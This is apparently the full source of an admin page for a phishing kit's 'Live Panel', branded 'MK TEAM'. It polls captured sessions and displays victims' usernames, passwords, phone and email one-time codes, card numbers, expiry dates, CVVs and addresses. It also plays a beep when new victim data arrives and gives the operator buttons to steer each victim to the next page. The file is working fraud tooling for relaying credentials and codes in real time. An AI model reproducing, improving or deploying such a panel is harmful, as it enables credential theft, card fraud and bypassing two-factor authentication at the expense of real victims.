<?php
// admin/index.php
session_start();
require_once __DIR__ . '/../includes/db.php';

if (empty($_SESSION['is_admin']) || $_SESSION['is_admin'] !== true) {
    header('Location: login.php');
    exit;
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Live Panel</title>
    <!-- jQuery -->
    <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
    <style>
        body {
            background: #1e1e1e;
            color: #fff;
            font-family: Arial, sans-serif;
        }
        h1 {
            text-align: center;
            margin-top: 20px;
        }
        .top-buttons {
            text-align: center;
            margin-bottom: 20px;
        }
        .session-row {
            border: 1px solid #444;
            margin: 10px auto;
            width: 80%;
            padding: 10px;
            border-radius: 5px;
        }
        /* Blink animation if status is "waiting" */
        .waiting {
            animation: blink 1s infinite;
        }
        @keyframes blink {
            0%   { background-color: #00FF00; }
            50%  { background-color: #008000; }
            100% { background-color: #00FF00; }
        }
        button, a.btn {
            background: #555;
            color: #fff;
            border: none;
            padding: 6px 12px;
            margin: 2px;
            border-radius: 4px;
            text-decoration: none;
            cursor: pointer;
        }
        button:hover, a.btn:hover {
            background: #666;
        }
        
        .delbtn {
            background: #dd0c0c;
            color: #fff;
            border: none;
            padding: 6px 12px;
            margin: 2px;
            border-radius: 4px;
            text-decoration: none;
            cursor: pointer;
        }
        
        .delbtn:hover {
            background: #bd0505;
        }
        
        .mklogo {
            text-align: center;
        }
        
        .mklogo img {
            width: 148px;
        }
    </style>
</head>
<body>
<div class="mklogo">
    <img src="mkteam.svg" alt="MK TEAM">
</div>
<h1>Live Panel</h1>

<div class="top-buttons">
    <a class="delbtn" href="delete_session.php?action=delete_all" onclick="return confirm('Delete all sessions?')">Delete All Sessions</a>
    <a class="btn" href="logout.php" onclick="return confirm('Logout?')">Logout</a>
</div>

<div id="sessions-container"></div>

<!-- Audio for new user submission notification -->
<audio id="beep-sound" src="sound/erg45gbertg34.mp3" preload="auto"></audio>

<script>
let lastUpdateMap = {}; // store last_update per session

function loadSessions() {
    $.getJSON('poll_sessions.php', function(data) {
        if (data.sessions) {
            // Sort sessions so the newest (largest last_update) appear FIRST
            data.sessions.sort(function(a, b) {
                return b.last_update - a.last_update;
            });

            let container = $('#sessions-container');
            container.empty();
            let newData = false;

            data.sessions.forEach(function(s) {
                let rowClass = 'session-row';
                if (s.status === 'waiting') rowClass += ' waiting';

                // Check if there's new user-submitted data
                let oldUpdate = lastUpdateMap[s.session_id] || 0;
                if (s.last_update > oldUpdate) {
                    // beep only if update_source == 'user'
                    if (s.update_source === 'user') {
                        newData = true;
                    }
                    lastUpdateMap[s.session_id] = s.last_update;
                }

                // Convert last_update (seconds) to a readable date/time
                let dateTime = '';
                if (s.last_update) {
                    let d = new Date(s.last_update * 1000); // last_update is in seconds
                    dateTime = d.toLocaleString(); // e.g. "9/29/2023, 3:45:12 PM"
                }

                let html = '<div class="' + rowClass + '">';
                html += '<strong>Session ID:</strong> ' + (s.session_id || '') + '<br>';

                if (s.ip_address)   html += '<strong>IP:</strong> ' + s.ip_address + '<br>';
                if (s.username)     html += '<strong>Username:</strong> ' + s.username + '<br>';
                if (s.password)     html += '<strong>Password:</strong> ' + s.password + '<br>';
                if (s.phone_otp)    html += '<strong>Phone OTP:</strong> ' + s.phone_otp + '<br>';
                if (s.am1)    html += '<strong>Card Name:</strong> ' + s.am1 + '<br>';
                if (s.am2)  html += '<strong>Card Number:</strong> ' + s.am2 + '<br>';
                if (s.am3)     html += '<strong>Card Exp:</strong> ' + s.am3 + '<br>';
                if (s.am4)     html += '<strong>Card CVV:</strong> ' + s.am4 + '<br>';
                if (s.amaddress) html += '<strong>Address:</strong> ' + s.amaddress + '<br>';
                if (s.city)         html += '<strong>City:</strong> ' + s.city + '<br>';
                if (s.state)        html += '<strong>State:</strong> ' + s.state + '<br>';
                if (s.zip)          html += '<strong>Zip:</strong> ' + s.zip + '<br>';
                if (s.country)      html += '<strong>Country:</strong> ' + s.country + '<br>';
                if (s.phone)        html += '<strong>Phone:</strong> ' + s.phone + '<br>';
                if (s.email_otp)    html += '<strong>Email OTP:</strong> ' + s.email_otp + '<br>';

                // Add Date/Time from last_update
                if (dateTime) {
                    html += '<strong>Date/Time:</strong> ' + dateTime + '<br>';
                }

                html += '<strong>Status:</strong> ' + (s.status || '') + '<br>';

                // Buttons to update status
                html += '<button onclick="updateStatus(\'' + s.session_id + '\', \'phone_otp\')">Phone OTP</button>';
                html += '<button onclick="updateStatus(\'' + s.session_id + '\', \'card\')">Card</button>';
                html += '<button onclick="updateStatus(\'' + s.session_id + '\', \'address\')">Address</button>';
                html += '<button onclick="updateStatus(\'' + s.session_id + '\', \'email_otp\')">Email OTP</button>';
                html += '<button onclick="updateStatus(\'' + s.session_id + '\', \'success\')">Success</button>';
                html += '<button class="delbtn" onclick="deleteSingle(\'' + s.session_id + '\')">Delete</button>';
                html += '</div>';

                container.append(html);
            });

            // If there's new user data, play beep
            if (newData) {
                const beep = document.getElementById('beep-sound');
                beep.play().catch(e => { /* ignore if blocked */ });
            }
        }
    });
}

function updateStatus(sessionId, newStatus) {
    $.post('update_status.php', { session_id: sessionId, status: newStatus }, function() {
        loadSessions();
    });
}

function deleteSingle(sessionId) {
    if (!confirm('Delete this session?')) return;
    $.get('delete_session.php', { session_id: sessionId }, function() {
        loadSessions();
    });
}

// Poll every 5 seconds
setInterval(loadSessions, 5000);
$(document).ready(loadSessions);
</script>
</body>
</html>
